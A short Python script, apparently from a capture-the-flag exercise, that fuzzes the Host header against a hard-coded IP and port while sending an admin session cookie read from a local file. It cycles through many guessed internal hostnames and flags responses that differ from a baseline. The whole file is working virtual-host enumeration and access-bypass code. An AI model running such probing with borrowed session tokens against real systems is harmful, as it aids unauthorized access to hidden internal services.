import time,urllib.request,urllib.error
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
def get(path, host=None):
    hdr={"Cookie":"ct_session="+ADMIN}
    if host: hdr["Host"]=host
    req=urllib.request.Request(B+path, headers=hdr)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(4000)
    except urllib.error.HTTPError as e: return e.code, e.read(4000)
    except Exception as e: return -1, str(e)[:100].encode()
base={}
for p in ["/","/room"]:
    base[p]=get(p); time.sleep(0.5)
print("baselines:", {p:(base[p][0],len(base[p][1])) for p in base}, flush=True)
words=["backoffice","back-office","backoffice-admin","admin","administrator","room","rooms","decisions","decision","decision-room","boardroom","board-room","warroom","war-room","situation-room","control-room","command-center","hq","headquarters","internal","intranet","staff","portal","console","panel","ops","ops-room","operator","operators","executive","exec","c-suite","board","council","chamber","sanctum","vault","inner","nucleus","core","brain","renderer","renderer-preview","worker","invite","orchestrator","continuum","continuum-edge","continuum-orchestrator","continuum-backoffice","continuum-room","continuum-decisions","continuum-internal","continuum-admin","edge","api","app","web","dashboard","site","frontend","backend","proxy","gateway","manage","management","leadership","directors","governance","oversight","authority","flagship","secret","private","secure","hidden","preview","warmup","cache","upstreams","incident","incident-console","noc","soc","mission-control","war-council","room-of-decisions","the-room","the-room-where-it-happens","real-decisions"]
hosts=list(dict.fromkeys(words))
for sfx in ["continuum.local","continuum","local","internal"]:
    for w in ["backoffice","admin","room","decisions","boardroom","warroom","situation-room","control-room","command-center","internal","staff","executive","council","hq","orchestrator","console","panel","portal","ops","vault","sanctum"]:
        hosts.append(f"{w}.{sfx}")
hosts += ["continuum.local","continuum.internal","continuum.corp","continuum.localhost","orchestrator.localhost","127.0.0.1","localhost","20.207.193.56","20.207.193.56:8796","continuum:3000","orchestrator:9000","backoffice.continuum.local:8796","room.continuum.local:8796","decisions.continuum.local:8796","admin.continuum.local:8796","orchestrator.continuum.local:9000"]
hosts=list(dict.fromkeys(hosts))
print("hosts",len(hosts),flush=True)
for h in hosts:
    for p in ["/","/room"]:
        st,body=get(p, h)
        if (st,body) != base[p]:
            print("DIFF host=",h,"path=",p,"status",st,"len",len(body),"base",base[p][0],len(base[p][1]),body[:200],flush=True)
        time.sleep(0.38)
print("DONE",len(hosts))
